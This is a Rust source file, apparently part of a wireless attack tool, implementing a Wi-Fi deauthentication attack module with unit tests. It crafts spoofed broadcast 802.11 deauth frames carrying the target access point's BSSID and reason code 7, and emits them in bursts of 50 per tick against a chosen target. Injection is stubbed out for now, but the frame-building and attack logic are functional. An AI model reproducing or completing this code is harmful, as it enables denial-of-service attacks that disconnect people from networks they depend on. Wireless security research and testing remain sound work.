//! Deauthentication attack.
//!
//! Placeholder logic for F5: no real packet injection yet (that lands with the
//! raw-socket layer). The module implements the full [`Attack`] contract so it
//! can be driven, ticked, and observed through the manager, and it emits
//! progress lines exactly as the real injection will.

use super::Attack;
use crate::config::{ChannelMode, Config, DeauthConfig};
use crate::core::event::LogLine;
use crate::model::{Frame, MacAddress, Target};

/// A broadcast-style deauthentication attack against a target.
pub struct Deauth {
    target: Target,
    config: DeauthConfig,
    /// Number of bursts emitted so far.
    bursts: u64,
    /// Total deauth frames emitted.
    deauths_sent: u64,
    pending_output: Vec<LogLine>,
}

/// Factory used by the registry.
pub fn build(target: Target, config: &Config) -> Box<dyn Attack> {
    Box::new(Deauth::new(target, config.deauth.clone()))
}

impl Deauth {
    /// Create a deauth attack from the given deauth configuration.
    pub fn new(target: Target, config: DeauthConfig) -> Self {
        Self {
            target,
            config,
            bursts: 0,
            deauths_sent: 0,
            pending_output: Vec::new(),
        }
    }

    /// Number of deauth frames emitted so far.
    pub fn deauths_sent(&self) -> u64 {
        self.deauths_sent
    }

    /// Number of bursts emitted so far.
    pub fn bursts(&self) -> u64 {
        self.bursts
    }

    /// Total deauth frames per burst, from the configuration.
    pub fn burst_size(&self) -> u32 {
        self.config.burst_size
    }
}

impl Attack for Deauth {
    fn name(&self) -> &str {
        "deauth"
    }

    fn channels(&self) -> Vec<u8> {
        match self.config.channel {
            ChannelMode::Fixed => {
                vec![
                    self.config
                        .fixed_channel
                        .map_or(self.target.id.channel.0, |c| c.0),
                ]
            }
            ChannelMode::Auto => vec![self.target.id.channel.0],
        }
    }

    fn on_packet(&mut self, frame: &Frame) -> Vec<Frame> {
        if frame.is_beacon() && frame.addr3 == Some(self.target.bssid) {
            let channel = frame
                .channel
                .map(|c| c.to_string())
                .unwrap_or_else(|| "?".to_string());
            self.pending_output.push(LogLine::info(format!(
                "target beacon heard on ch {channel}"
            )));
        }
        Vec::new()
    }

    fn on_tick(&mut self) -> Vec<Frame> {
        self.bursts += 1;
        self.deauths_sent += u64::from(self.config.burst_size);
        self.pending_output.push(LogLine::info(format!(
            "deauth burst {} pkt -> {} ({}, {} total sent)",
            self.config.burst_size, self.target.bssid, self.target.id.ssid, self.deauths_sent
        )));
        let channel = self.channels()[0];
        (0..self.config.burst_size)
            .map(|_| self.build_deauth_frame(channel))
            .collect()
    }

    fn output(&self) -> Vec<LogLine> {
        self.pending_output.clone()
    }

    fn clear_output(&mut self) {
        self.pending_output.clear();
    }

    fn cleanup(&mut self) {}
}

impl Deauth {
    /// Craft a broadcast disassociation frame for the target on `channel`.
    ///
    /// Reason code 7 means "class 3 frame received from a nonassociated
    /// station", the standard forced-logoff deauth.
    fn build_deauth_frame(&self, channel: u8) -> Frame {
        let mut raw = Vec::with_capacity(24);
        raw.extend_from_slice(&[0xc0, 0x00]); // frame control: deauth
        raw.extend_from_slice(&[0x00, 0x00]); // duration
        raw.extend_from_slice(&MacAddress::BROADCAST.0);
        raw.extend_from_slice(&self.target.bssid.0);
        raw.extend_from_slice(&self.target.bssid.0);
        raw.extend_from_slice(&[0x00, 0x00]); // sequence
        raw.extend_from_slice(&[0x07, 0x00]); // reason: class-3 non-associated
        Frame {
            raw,
            addr1: Some(MacAddress::BROADCAST),
            addr2: Some(self.target.bssid),
            addr3: Some(self.target.bssid),
            subtype: Some(12),
            channel: Some(channel),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::{Channel, Frame, MacAddress};

    fn target() -> Target {
        Target::new("iPhone", Channel(6), "A2:DB:22:AF:08:A0".parse().unwrap())
    }

    fn frame(subtype: u8, addr3: MacAddress) -> Frame {
        Frame {
            raw: vec![],
            addr1: Some(MacAddress::BROADCAST),
            addr2: Some("00:11:22:33:44:55".parse().unwrap()),
            addr3: Some(addr3),
            subtype: Some(subtype),
            channel: Some(6),
        }
    }

    #[test]
    fn auto_channel_follows_target() {
        let deauth = Deauth::new(target(), DeauthConfig::default());
        assert_eq!(deauth.channels(), vec![6]);
    }

    #[test]
    fn fixed_channel_overrides_target() {
        let config = DeauthConfig {
            channel: ChannelMode::Fixed,
            fixed_channel: Some(Channel(11)),
            ..DeauthConfig::default()
        };
        let deauth = Deauth::new(target(), config);
        assert_eq!(deauth.channels(), vec![11]);
    }

    #[test]
    fn tick_emits_a_burst_and_output() {
        let mut deauth = Deauth::new(target(), DeauthConfig::default());
        deauth.on_tick();
        deauth.on_tick();
        assert_eq!(deauth.bursts(), 2);
        assert_eq!(deauth.deauths_sent(), 100);
        assert_eq!(deauth.burst_size(), 50);
        assert_eq!(deauth.output().len(), 2);
        deauth.clear_output();
        assert!(deauth.output().is_empty());
    }

    #[test]
    fn tick_returns_a_burst_of_deauth_frames() {
        let mut deauth = Deauth::new(target(), DeauthConfig::default());
        let frames = deauth.on_tick();
        assert_eq!(frames.len(), 50);
        for frame in &frames {
            assert!(frame.is_deauth(), "expected a deauth frame");
            assert_eq!(frame.addr2, Some(target().bssid));
            assert_eq!(frame.addr3, Some(target().bssid));
            assert_eq!(frame.channel, Some(6));
        }
    }

    #[test]
    fn beacon_from_target_is_logged() {
        let mut deauth = Deauth::new(target(), DeauthConfig::default());
        let injected = deauth.on_packet(&frame(8, "A2:DB:22:AF:08:A0".parse().unwrap()));
        assert!(injected.is_empty());
        assert_eq!(deauth.output().len(), 1);
        assert!(deauth.output()[0].message.contains("target beacon"));
    }

    #[test]
    fn beacon_from_other_bssid_is_ignored() {
        let mut deauth = Deauth::new(target(), DeauthConfig::default());
        let _ = deauth.on_packet(&frame(8, "00:99:88:77:66:55".parse().unwrap()));
        assert!(deauth.output().is_empty());
    }
}
